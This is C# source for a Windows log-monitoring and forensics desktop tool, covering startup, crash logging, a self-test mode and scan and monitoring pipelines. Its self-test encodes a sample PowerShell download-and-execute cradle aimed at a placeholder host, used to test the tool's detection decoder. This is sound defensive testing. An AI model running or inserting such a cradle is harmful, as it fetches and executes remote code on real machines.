using System.Security.Cryptography;
using System.Windows;
using Wlm.Backend;

namespace Wlm;

public partial class App : Application
{
    public static WlmCore Core { get; private set; } = null!;

    protected override void OnStartup(StartupEventArgs e)
    {
        base.OnStartup(e);

        Controls.SmartScrollManager.Register();
        Controls.DataGridReadability.Register();
        Core = new WlmCore();
        RegisterGlobalExceptionHandlers();
        Backend.LocalizationService.Apply(Core.State.Settings.UiLanguage);
        Controls.ThemeManager.Apply(string.Equals(Core.State.Settings.ThemeMode, "Light", StringComparison.OrdinalIgnoreCase));

        // Optional headless self-check mode (--self-test) for automated verification
        if (e.Args.Any(a => a.Equals("--self-test", StringComparison.OrdinalIgnoreCase)))
        {
            RunSelfTestAndExit();
            return;
        }

        var win = new MainWindow(Core);
        MainWindow = win;
        win.Show();
    }

    private void RegisterGlobalExceptionHandlers()
    {
        DispatcherUnhandledException += (_, args) =>
        {
            RecordCrash("DispatcherUnhandledException", args.Exception);
            args.Handled = true;
            try
            {
                MessageBox.Show(
                    $"WLMM caught an unexpected error and stayed open instead of closing:\n\n{args.Exception.Message}\n\nDetails logged to:\n{Path.Combine(Core.State.DataRoot, "crash.log")}",
                    "WLMM Unexpected Error",
                    MessageBoxButton.OK,
                    MessageBoxImage.Warning);
            }
            catch { }
        };
        AppDomain.CurrentDomain.UnhandledException += (_, args) =>
        {
            if (args.ExceptionObject is Exception ex) RecordCrash("UnhandledException", ex);
        };
        TaskScheduler.UnobservedTaskException += (_, args) =>
        {
            RecordCrash("UnobservedTaskException", args.Exception);
            args.SetObserved();
        };
    }

    private void RecordCrash(string source, Exception ex)
    {
        try
        {
            var crashPath = Path.Combine(Core.State.DataRoot, "crash.log");
            File.AppendAllText(crashPath, $"[{DateTimeOffset.UtcNow:u}] [{source}] {ex}\r\n{new string('-', 60)}\r\n");
            Core.Audit.Record("APP_ERROR", source, "Caught", ex.Message);
        }
        catch { }
    }

    private void RunSelfTestAndExit()
    {
        var posture = Core.Posture.CollectPosture();
        var integ = Core.Audit.VerifyIntegrity();

        // Validate built-in Sysmon XML XXE-safely
        var tmpXml = Path.Combine(Path.GetTempPath(), $"wlmm-sysmon-selftest-{Guid.NewGuid():N}.xml");
        bool xmlOk;
        string xmlDetail;
        try
        {
            File.WriteAllText(tmpXml, Core.Posture.GetEmbeddedSysmonXml());
            (xmlOk, _, xmlDetail) = WinVerifyTrustHelper.ValidateXmlXxeSafe(tmpXml);
        }
        finally
        {
            try { if (File.Exists(tmpXml)) File.Delete(tmpXml); } catch { }
        }

        // Probe real Win32 WinVerifyTrust P/Invoke on an embedded-signed Microsoft binary
        var dotnetExe = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "dotnet", "dotnet.exe");
        var probeTarget = File.Exists(dotnetExe) ? dotnetExe : Path.Combine(Environment.SystemDirectory, "notepad.exe");
        var sigRes = WinVerifyTrustHelper.VerifyMicrosoftAuthenticode(probeTarget);

        // Probe safe PowerShell Base64 UTF-16LE decoder & Shannon entropy
        var sampleB64 = Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"));
        var decOk = LogIntelligenceEngine.TryDecodeBase64(sampleB64, utf16Preferred: true, out var decText, out _) && decText.Contains("DownloadString");
        var ent = LogIntelligenceEngine.ComputeShannonEntropy(sampleB64);

        // Probe DFIR collectors, Sigma-YAML parser, Compliance matrix & Forensic Case Bundle .zip
        var persCount = DfirArtifactsCollector.CollectPersistenceEntries().Count;
        var procCount = DfirArtifactsCollector.CollectRunningProcesses().Count;
        var sigmaOk = CustomHuntEngine.ParseSigmaYaml("title: Test\nlevel: high\ntags:\n  - attack.t1059\ndetection:\n  EventID:\n    - 4688\n  keywords:\n    - powershell") is not null;
        var fwCount = CustomHuntEngine.BuildComplianceMatrix(posture).Count;
        var (zipPath, _, zipLen, zipSha) = Core.Retention.ExportForensicCaseBundleZip(Core.Intelligence, Core.Posture, Core.Hunt);
        bool zipOk = File.Exists(zipPath) && zipLen > 100 && zipSha.Length == 64;
        try { if (File.Exists(zipPath)) File.Delete(zipPath); } catch { }

        var (osRole, isServer, isDc) = TelemetryPostureService.DetectOsRole();
        var disableCheck = Core.Posture.Engine.BuildDisableVerificationReport();
        Core.TrackingDb.LoadAll();
        Core.Corpus.LoadAll();
        var gProbe = Core.TrackingDb.Lookup("8.8.8.8");
        var mitreProbe = Core.TrackingDb.LookupMitre("T1059.001");
        Console.WriteLine($"WLMM_NATIVE_OK=true|OS={osRole}|IsServer={isServer}|IsDC={isDc}|IsAdmin={Core.State.IsAdmin}|Lang={LocalizationService.ActiveCode}|RTL={LocalizationService.IsRtl}|LangCount={LocalizationService.Languages.Count - 1}|PostureScore={posture.ComplianceScore}|EntActive={Core.State.EnterpriseLoggingActive}|EntLabel={Core.State.EnterpriseStatusLabel}|CoreOn={disableCheck.EnabledCoreCount}/{disableCheck.TotalCoreCount}|Checks={posture.Checks.Count}|Rules={Core.Threats.Rules.Count}|TrackingDB={Core.TrackingDb.LoadedMmdbCount}mmdb/{Core.TrackingDb.ThreatFeedCount}ioc/{Core.TrackingDb.MitreTechniqueCount}mitre/{Core.TrackingDb.WorldShapes.Count}shapes|Corpus={Core.Corpus.ExternalRuleCount}rules/{Core.Corpus.LolbasCount}lolbas/{Core.Corpus.LolDriversCount}drivers/{Core.Corpus.AtomicTechniqueCount}atomic/{Core.Corpus.EvtxSampleCount}evtx|Geo8888={gProbe.CountryCode}:{gProbe.Asn}|MitreT1059={mitreProbe is not null}|IntelDecoder={decOk}|Entropy={ent:0.00}|Persistence={persCount}|Procs={procCount}|SigmaOk={sigmaOk}|Frameworks={fwCount}|CaseZipOk={zipOk}|SysmonXmlValid={xmlOk}|WinVerifyTrustProbe={sigRes.IsValid}({sigRes.StatusCodeHex})|Audit={integ}");
        Core.Dispose();
        Shutdown(0);
    }

    protected override void OnExit(ExitEventArgs e)
    {
        try { Core?.Dispose(); } catch { }
        base.OnExit(e);
    }
}

public sealed class WlmCore : IDisposable
{
    public WlmAuditTrail Audit { get; }
    public WlmState State { get; }
    public TrackingDbService TrackingDb { get; }
    public ThreatIntelCorpusService Corpus { get; }
    public ThreatDetectionEngine Threats { get; }
    public LogIntelligenceEngine Intelligence { get; }
    public CustomHuntEngine Hunt { get; }
    public DriveDeepScanner Scanner { get; }
    public WindowsEventMonitor EventMonitor { get; }
    public FileLogMonitor FileMonitor { get; }
    public TelemetryPostureService Posture { get; }
    public RetentionExportService Retention { get; }

    private readonly object _pipelineLock = new();

    public WlmCore()
    {
        var token = Convert.ToHexStringLower(RandomNumberGenerator.GetBytes(32));
        Audit = new WlmAuditTrail();
        State = new WlmState(Audit, token);
        TrackingDb = new TrackingDbService(State.DataRoot);
        Corpus = new ThreatIntelCorpusService(State.DataRoot);
        Threats = new ThreatDetectionEngine { TrackingDb = TrackingDb, Corpus = Corpus };
        Intelligence = new LogIntelligenceEngine();
        Hunt = new CustomHuntEngine(State.DataRoot);
        State.GeoEnricher = TrackingDb.EnrichEvent;
        State.ThreatEvaluator = ev => Threats.Evaluate(ev) ?? Hunt.EvaluateLiveIoc(ev);
        State.IntelligenceObserver = Intelligence.Observe;
        TrackingDb.EnsureLoadedAsync();
        Corpus.EnsureLoadedAsync();
        Scanner = new DriveDeepScanner(State);
        EventMonitor = new WindowsEventMonitor(State);
        FileMonitor = new FileLogMonitor(State);
        Posture = new TelemetryPostureService(State);
        Retention = new RetentionExportService(State);

        Audit.Record("WLMM_NATIVE_START", Environment.MachineName, "Success", $"Pure WPF WinExe | IsAdmin={State.IsAdmin} | DataRoot={State.DataRoot}");
        _ = Task.Run(() => { try { Posture.CollectPosture(); } catch { } });
    }

    public bool StartScanAndMonitor()
    {
        CancellationTokenSource cts;
        lock (_pipelineLock)
        {
            if (State.Phase is MonitoringPhase.Scanning or MonitoringPhase.Monitoring)
                return false;
            State.ActivePipelineCts?.Cancel();
            cts = new CancellationTokenSource();
            State.ActivePipelineCts = cts;
            State.Phase = MonitoringPhase.Scanning;
        }
        State.Broadcast("phase", "Scanning");

        _ = Task.Run(async () =>
        {
            try
            {
                var discovered = await Scanner.RunDeepScanAsync(cts.Token);
                if (cts.IsCancellationRequested)
                {
                    ResetPhaseIfActive(cts);
                    return;
                }

                StartWatchersOnDiscovered(discovered, cts);
            }
            catch (OperationCanceledException)
            {
                EventMonitor.Stop();
                FileMonitor.Stop();
                ResetPhaseIfActive(cts);
            }
            catch (Exception ex)
            {
                EventMonitor.Stop();
                FileMonitor.Stop();
                State.ScanProgress.Stage = "Error";
                State.ScanProgress.IsScanning = false;
                State.ScanProgress.ErrorMessage = ex.Message;
                ResetPhaseIfActive(cts);
                Audit.Record("MONITORING_START", "Pipeline", "Failed", ex.Message);
                State.Broadcast("scan_progress", State.ScanProgress);
            }
        });
        return true;
    }

    public bool StartMonitoringExisting()
    {
        var existing = State.GetSources();
        if (existing.Count == 0)
            return StartScanAndMonitor();

        CancellationTokenSource cts;
        lock (_pipelineLock)
        {
            if (State.Phase is MonitoringPhase.Scanning or MonitoringPhase.Monitoring)
                return false;
            State.ActivePipelineCts?.Cancel();
            cts = new CancellationTokenSource();
            State.ActivePipelineCts = cts;
        }
        StartWatchersOnDiscovered(existing, cts);
        return true;
    }

    private void StartWatchersOnDiscovered(List<DiscoveredLogSource> sources, CancellationTokenSource cts)
    {
        lock (_pipelineLock)
        {
            if (cts.IsCancellationRequested || !ReferenceEquals(State.ActivePipelineCts, cts))
            {
                if (ReferenceEquals(State.ActivePipelineCts, cts))
                    State.Phase = MonitoringPhase.Idle;
                State.Broadcast("phase", State.Phase.ToString());
                return;
            }
            State.Phase = MonitoringPhase.Monitoring;
            State.MonitoringStartedUtc = DateTimeOffset.UtcNow;
        }
        State.Broadcast("phase", "Monitoring");
        State.Broadcast("status", State.BuildStatus());

        EventMonitor.Start(sources, cts.Token);
        FileMonitor.Start(sources, cts.Token);

        var enabledCount = sources.Count(s => s.MonitorEnabled);
        var enabledCh = sources.Count(s => s.Kind == LogSourceKind.WindowsEventChannel && s.MonitorEnabled && s.Accessible && s.OsEnabled);
        var enabledFiles = sources.Count(s => s.Kind is LogSourceKind.ThirdPartyFileLog or LogSourceKind.SystemFileLog or LogSourceKind.PowerShellTranscript && s.MonitorEnabled && s.Accessible);
        Audit.Record("MONITORING_START", $"{enabledCount} enabled source(s)", "Success",
            $"Queued {enabledCh} event channel(s) & {enabledFiles} file log(s) for live async watcher startup.");
        State.Broadcast("status", State.BuildStatus());
    }

    private void ResetPhaseIfActive(CancellationTokenSource cts)
    {
        lock (_pipelineLock)
        {
            if (!ReferenceEquals(State.ActivePipelineCts, cts)) return;
            State.Phase = MonitoringPhase.Idle;
            State.MonitoringStartedUtc = null;
        }
        State.Broadcast("phase", "Idle");
        State.Broadcast("status", State.BuildStatus());
    }

    public void StopMonitoring()
    {
        lock (_pipelineLock)
        {
            State.Phase = MonitoringPhase.Stopping;
            State.ActivePipelineCts?.Cancel();
            EventMonitor.Stop();
            FileMonitor.Stop();
            State.Phase = MonitoringPhase.Idle;
            State.MonitoringStartedUtc = null;
        }
        Audit.Record("MONITORING_STOP", "All Watchers", "Success", "Stopped gracefully inside WLMM.");
        State.Broadcast("phase", "Idle");
        State.Broadcast("status", State.BuildStatus());
    }

    public bool StartDeepScanOnly()
    {
        if (State.ScanProgress.IsScanning) return false;
        var cts = new CancellationTokenSource();
        lock (_pipelineLock)
        {
            if (State.Phase == MonitoringPhase.Idle) State.ActivePipelineCts = cts;
        }
        _ = Task.Run(async () =>
        {
            try
            {
                await Scanner.RunDeepScanAsync(cts.Token);
                State.Broadcast("status", State.BuildStatus());
            }
            catch { }
        });
        return true;
    }

    public void CancelScan()
    {
        lock (_pipelineLock) { State.ActivePipelineCts?.Cancel(); }
    }

    public void ReloadLiveWatchersIfMonitoring()
    {
        if (State.Phase == MonitoringPhase.Monitoring && State.ActivePipelineCts is not null && !State.ActivePipelineCts.IsCancellationRequested)
        {
            var current = State.GetSources();
            EventMonitor.Start(current, State.ActivePipelineCts.Token);
            FileMonitor.Start(current, State.ActivePipelineCts.Token);
        }
    }

    public void Dispose()
    {
        EventMonitor.Dispose();
        FileMonitor.Dispose();
        TrackingDb.Dispose();
        State.Shutdown();
    }
}
